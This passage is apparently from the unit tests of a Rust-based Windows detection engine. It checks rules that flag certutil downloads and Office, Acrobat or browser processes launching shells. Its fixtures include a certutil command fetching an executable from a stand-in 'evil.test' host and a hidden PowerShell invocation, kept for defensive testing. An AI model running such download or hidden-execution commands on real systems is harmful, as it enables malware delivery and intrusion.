        let mut wrong_kind = process_create(
            Some(r"C:\Windows\System32\certutil.exe"),
            None,
            Some("certutil -urlcache -f http://evil.test/a.exe"),
        );
        wrong_kind.kind = EventKind::PowershellPipeline;
        events.push(wrong_kind);

        LolbinDownload.apply(&mut events);
        assert!(events.iter().all(|e| e.flags.is_empty()));
    }

    #[test]
    fn office_spawns_shell_flags_office_and_browser_parents_with_right_severity() {
        let office_parents = [
            r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
            r"C:\Program Files\Microsoft Office\EXCEL.EXE",
            r"C:\Program Files\Microsoft Office\POWERPNT.EXE",
            r"C:\Program Files\Microsoft Office\OUTLOOK.EXE",
            r"C:\Program Files\Microsoft Office\MSACCESS.EXE",
            r"C:\Program Files\Microsoft Office\MSPUB.EXE",
            r"C:\Program Files\Microsoft Office\ONENOTE.EXE",
            r"C:\Program Files\Microsoft Office\VISIO.EXE",
            r"C:\Program Files (x86)\Adobe\Acrobat Reader DC\Reader\AcroRd32.exe",
            r"C:\Program Files\Adobe\Acrobat DC\Acrobat\Acrobat.exe",
        ];
        let browser_parents = [
            r"C:\Program Files\Google\Chrome\Application\chrome.exe",
            r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
            r"C:\Program Files\Mozilla Firefox\firefox.exe",
            r"C:\Program Files\Internet Explorer\iexplore.exe",
            r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe",
        ];
        let children = [
            r"C:\Windows\System32\cmd.exe",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            r"C:\Program Files\PowerShell\7\pwsh.exe",
            r"C:\Windows\System32\wscript.exe",
            r"C:\Windows\System32\cscript.exe",
            r"C:\Windows\System32\mshta.exe",
            r"C:\Windows\System32\rundll32.exe",
            r"C:\Windows\System32\regsvr32.exe",
            r"C:\Windows\System32\certutil.exe",
            r"C:\Windows\System32\bitsadmin.exe",
            r"C:\Windows\System32\schtasks.exe",
        ];

        for parent in office_parents {
            for child in children {
                let mut ev = vec![process_create(
                    Some(child),
                    Some(parent),
                    Some("powershell -nop -w hidden -c whoami"),
                )];
                OfficeSpawnsShell.apply(&mut ev);
                assert_eq!(ev[0].flags.len(), 1, "{parent} -> {child}");
                assert_eq!(ev[0].flags[0].rule, "office_spawns_shell");
                assert_eq!(ev[0].flags[0].severity, Severity::High);
                assert_eq!(ev[0].flags[0].attack, ["T1204.002", "T1566.001"]);
            }
        }

        let mut reason_check = vec![process_create(
            Some(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
            Some(r"C:\Program Files\Microsoft Office\WINWORD.EXE"),
            Some("powershell -nop -w hidden"),
        )];
        OfficeSpawnsShell.apply(&mut reason_check);
        assert_eq!(
            reason_check[0].flags[0].reason,
            "WINWORD.EXE started powershell.exe: powershell -nop -w hidden"
        );

        for parent in browser_parents {
            for child in children {
                let mut ev = vec![process_create(
                    Some(child),
                    Some(parent),
                    Some("cmd.exe /c whoami"),
                )];
                OfficeSpawnsShell.apply(&mut ev);
                assert_eq!(ev[0].flags.len(), 1, "{parent} -> {child}");
                assert_eq!(ev[0].flags[0].severity, Severity::Medium);
                assert_eq!(ev[0].flags[0].attack, ["T1189", "T1204"]);
            }
        }
    }

    #[test]
    fn office_spawns_shell_ignores_benign_parents_children_and_missing_fields() {
        let mut events = vec![
            process_create(
                Some(r"C:\Windows\System32\cmd.exe"),
                Some(r"C:\Windows\explorer.exe"),
                Some("cmd.exe"),
            ),
            process_create(
                Some(r"C:\Windows\splwow64.exe"),
                Some(r"C:\Program Files\Microsoft Office\WINWORD.EXE"),
                Some("C:\\Windows\\splwow64.exe"),
            ),
            process_create(
                Some(r"C:\Windows\System32\notepad.exe"),
                Some(r"C:\Program Files\Google\Chrome\Application\chrome.exe"),
                Some("notepad.exe"),
            ),
            process_create(Some(r"C:\Windows\System32\cmd.exe"), None, Some("cmd.exe")),
            process_create(
                None,
                Some(r"C:\Program Files\Microsoft Office\WINWORD.EXE"),
                Some("cmd.exe"),
            ),
        ];

        OfficeSpawnsShell.apply(&mut events);
        assert!(events.iter().all(|e| e.flags.is_empty()));
    }
}
